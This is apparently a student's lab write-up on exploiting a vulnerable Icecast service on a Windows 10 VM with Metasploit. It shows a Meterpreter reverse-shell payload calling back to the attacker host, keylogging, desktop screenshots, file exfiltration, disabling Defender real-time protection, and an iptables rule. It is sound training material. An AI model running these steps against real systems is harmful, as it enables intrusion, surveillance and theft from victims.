# Lab 7 – Meterpreter Post-Exploitation & Port Forwarding

## Objective
Exploit a vulnerable Icecast installation on Windows 10 via Metasploit, obtain a Meterpreter session, perform post-exploitation enumeration (system info, screenshots, keylogging, file transfer), and demonstrate firewall-rule manipulation with `iptables`.

## 1. Setting Up the Vulnerable Target
- Downloaded the **Icecast** installer to the Windows 10 VM:
  `https://ftp.osuosl.org/pub/xiph/releases/icecast/`
- Ran the installer.
- Opened an elevated PowerShell and disabled real-time antivirus protection:
  ```powershell
  PS C:\> Set-MpPreference -DisableRealtimeMonitoring $true
  ```

![Step 1](screenshots/step01.png)
![Step 2](screenshots/step02.png)
![Step 3](screenshots/step03.png)

## 2. Exploitation via Metasploit
On Kali Linux:

```
msf > search icecast
msf > use exploit/windows/http/icecast_header
msf > set PAYLOAD windows/meterpreter/reverse_tcp
msf > set RHOST <Windows10_IP>
msf > set LHOST <KaliLinux_IP>
msf > show options
```

Ran the Icecast executable as Administrator on the target, then launched the exploit as a background job:

```
msf > exploit -j
msf > sessions -l
msf > sessions -i 1
```

![Step 4](screenshots/step04.png)
![Step 5](screenshots/step05.png)
![Step 6](screenshots/step06.png)
![Step 7](screenshots/step07.png)
![Step 8](screenshots/step08.png)
![Step 9](screenshots/step09.png)

## 3. Meterpreter Post-Exploitation Enumeration
```
meterpreter > sysinfo
meterpreter > getuid
meterpreter > ps
meterpreter > pwd
meterpreter > ls
meterpreter > shell
```

From the dropped `cmd.exe` shell:
```
C:\> hostname
C:\> whoami
C:\> ipconfig
```

![Step 10](screenshots/step10.png)
![Step 11](screenshots/step11.png)
![Step 12](screenshots/step12.png)
![Step 13](screenshots/step13.png)
![Step 14](screenshots/step14.png)
![Step 15](screenshots/step15.png)
![Step 16](screenshots/step16.png)
![Step 17](screenshots/step17.png)
![Step 18](screenshots/step18.png)

## 4. Screenshot of the Victim's Desktop
```
meterpreter > screenshot -p /tmp/my_screen.jpg
```
Viewed the captured screenshot in Firefox on Kali via `file:///tmp/my_screen.jpg`.

![Step 19](screenshots/step19.png)
![Step 20](screenshots/step20.png)

## 5. Keylogging
```
meterpreter > keyscan_start
meterpreter > keyscan_dump
meterpreter > keyscan_stop
```

![Step 21](screenshots/step21.png)
![Step 22](screenshots/step22.png)

## 6. File Download / Upload
```
meterpreter > help download
meterpreter > help upload
meterpreter > download C:\\tools\\nc.exe /tmp/
meterpreter > upload /tmp/test.txt /tools
```
Verified the downloaded file on Kali:
```bash
ls /tmp
```

![Step 23](screenshots/step23.png)
![Step 24](screenshots/step24.png)
![Step 25](screenshots/step25.png)
![Step 26](screenshots/step26.png)

## 7. Firewall Rule Manipulation on Ubuntu
```bash
iptables -A INPUT -s <Kali_IP> -p tcp --dport 22 -j DROP
iptables -L
ssh georgia@<Ubuntu_IP>
```
This blocked SSH access from the Kali machine to Ubuntu on port 22.

![Step 27](screenshots/step27.png)
![Step 28](screenshots/step28.png)
![Step 29](screenshots/step29.png)
![Step 30](screenshots/step30.png)

## 8. Cleanup
```
meterpreter > exit
msf > exit
```
Icecast was uninstalled via **Windows Settings → Apps → Icecast v2.0.0 → Uninstall**.

![Step 31](screenshots/step31.png)
![Step 32](screenshots/step32.png)
![Step 33](screenshots/step33.png)
![Step 34](screenshots/step34.png)

## Key Takeaways
- Outdated/vulnerable services (Icecast) can be exploited remotely to gain a Meterpreter session with the privileges of the running process.
- Meterpreter provides extensive post-exploitation capability: system enumeration, screenshots, keylogging, and file exfiltration/upload.
- `iptables` rules can be used to selectively block traffic (e.g., SSH from a specific host) as a defensive (or anti-forensic) measure.
